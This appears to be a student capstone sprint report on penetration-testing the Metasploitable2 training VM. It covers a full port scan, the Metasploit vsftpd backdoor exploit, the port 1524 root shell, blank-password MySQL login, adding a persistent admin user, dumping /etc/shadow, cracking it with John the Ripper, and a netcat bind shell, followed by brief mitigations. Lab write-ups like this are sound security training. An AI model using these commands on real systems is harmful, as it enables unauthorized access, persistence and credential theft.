# Deliverable Statement:
* Sprint one is mainly locating exploits on Metasploitable2 using Metasploit and/or Burpsuite.

# Objectives:
* Find as many exploits I can by using Metasploit on Metasploitable2
* Use the exploits found
* Document everything I do
* Mitigation

# Tasks:
* [Task Board](https://github.com/bgates17/CCC-410-Capstone/projects/3)
* All of my tasks were completed so I decided to also get Nessus set up for my next sprint. I was also going to make my own back door on Metasploit, but I ran out of time and decided to do it next week.

# Problems:
* My msfconsole wasn't able to access the database needed to use db. A quick fix was to do the following.
* `service postgresql start`
* `msfdb init`
* `msfconsole`

# Testing on Metasploitable2:
## Scanning for Vulnerabilities
* `db_nmap -v -T4 -PA -sV --version-all --osscan-guess -A -sS -p 1-65535 192.168.1.83`
* `services`
* Listed will be all of the open ports, what is running on those ports, and sometimes the version.

### Open Ports of Interest (Not all ports are included, just ones that seem vulnerable)
* Port 21: vsftpd 2.3.4
* Port 22: OpenSSH 4.7p1 Debian
* Port 23: Linux telnetd
* Port 25: Postfix smtpd
* Port 53: ISC BIND 9.4.2
* Port 80: Apache httpd 2.2.8
* Port 139/445: Samba smbd 3.x - 4.x
* Port 513: OpenBSD or Solaris rlogind
* Port 514: Shell
* Port 1524: Metasploitable root shell
* Port 2121: ProFTPD 1.3.1
* Port 3306: MySQL 5.0.5.1
* Port 5432: PostgreSQL DB 8.3.0 - 8.3.7
* Port 5900: VNC Protocol 3.3

## Gaining Access via Open Ports
* Let's try a few ports!!

### Port 21: vsftpd 2.3.4
* Using google or msfconsole, find an exploit
* `search vsftpd`
* An exploit will be shown. Use that exploit
* `use exploit/unix/ftp/vsftpd_234_backdoor`
* Now we need to configure the exploit so we can run it at Metasploitable2. Use "info" to see variables needed for configuration.
* `set RHOST 192.168.1.83`
* `set RPORT 21`
* `run`
* We now have access to the target as root

### Port 1524: Metasploitable root shell
* Using google for this one I found an exploit.
* `telnet 192.168.1.83 1524`

### Port 3306: MySQL 5.0.5.1
* `search MYSQL 5.0.5.1`
* A ton of exploits came up, but I went with "scanner/mysql/mysql_login"
* Set the RHOST, RPORT, USERNAME = ROOT, USER_AS_PASS = true, and change BLANK_PASSWORDS to true
* `run`
* MYSQL creds are "root:" which means there is no password. If there was a password, we could create a password file to use on the same exploit and it would try all the passwords.
* `mysql -h 192.168.1.83 -u root`

## Using our Shells
### Add Sudo User
* First, I want to ensure access to the target just incase users/passwords get removed.
* `adduser ben`
* `usermod -aG admin ben`

### Find User Credentials
* `cat /etc/passwd`
* This is a list of all users
* Copy and paste the list into a text file on Kali
* `cat /etc/shadow-`
* This is a list of all hashed passwords
* Copy and paste the list into a text file on Kali also
* We are ready for John the Ripper

## Using John the Ripper
* John the ripper is already installed on Kali 2019
* First, we unshadow the files by combining them with the following command
* `unshadow /root/Desktop/users /root/Desktop/shadow > unshadowed.db`
* The above command takes the passwd and shadow files and combines them into the unshadowed file
* Next we want to run John on the file
* `sudo john -show /root/Desktop/unshadowed.db`
* The username and passwords will then be listed

### Results from John
* After using John, I was left with a few accounts and passwords
* `sys:batman`
* `klog:123456789`
* `msfadmin:msfadmin`
* `postgres:postgres`
* `user:user`
* `service:service`

## Mitigation:
* First and foremost, getting rid of all unneeded applications and open ports is the easiest way to secure the server. Also, updating everything that is left will limit the vulnerabilities.

### Examples
* Telnet is not needed. SSH can be used instead. We can easily disable telnet by either closing the port or commenting out telnet in the configuration file
* On port 21, VSFTP can easily be updated to the latest version to fix all vulnerabilities
* On port 1524, the metasploitable back door open shell, we can get rid of the backdoor by deleting it in the file. In this case, the backdoor is located in the /etc/inetd.conf file. Once deleted and restarted, the backdoor will be closed.
* There are many more ways to secure the metasploitable 2 web server, but most of it comes down to getting rid of unneeded programs and updating the ones needed.

# Creating a Backdoor
## On Metasploitable
* `nc –l -p 6996 -e /bin/bash`

## On Kali
* `nc 192.168.1.83 6996`

# Setting up Nessus
* Register at this [link.](https://www.tenable.com/products/nessus/nessus-essentials)
* Download Nessus for Kali [here.](https://www.tenable.com/downloads/nessus?loginAttempted=true)
* `sudo dpkg -i Nessus-8.11.0-debian_amd64.deb`
* `systemctl start nessusd.service`
* Go to `https://kali:8834/`
* Type in the activation code
* Create an account
* Wait for Nessus to initialize

# Sources:
* [John the Ripper](https://tools.kali.org/password-attacks/john)
* [Metasploitable Mitigation](https://akvilekiskis.com/work/metasploitable/index.html)
* [Nessus](https://linuxhint.com/nessus_installation_kali_linux/)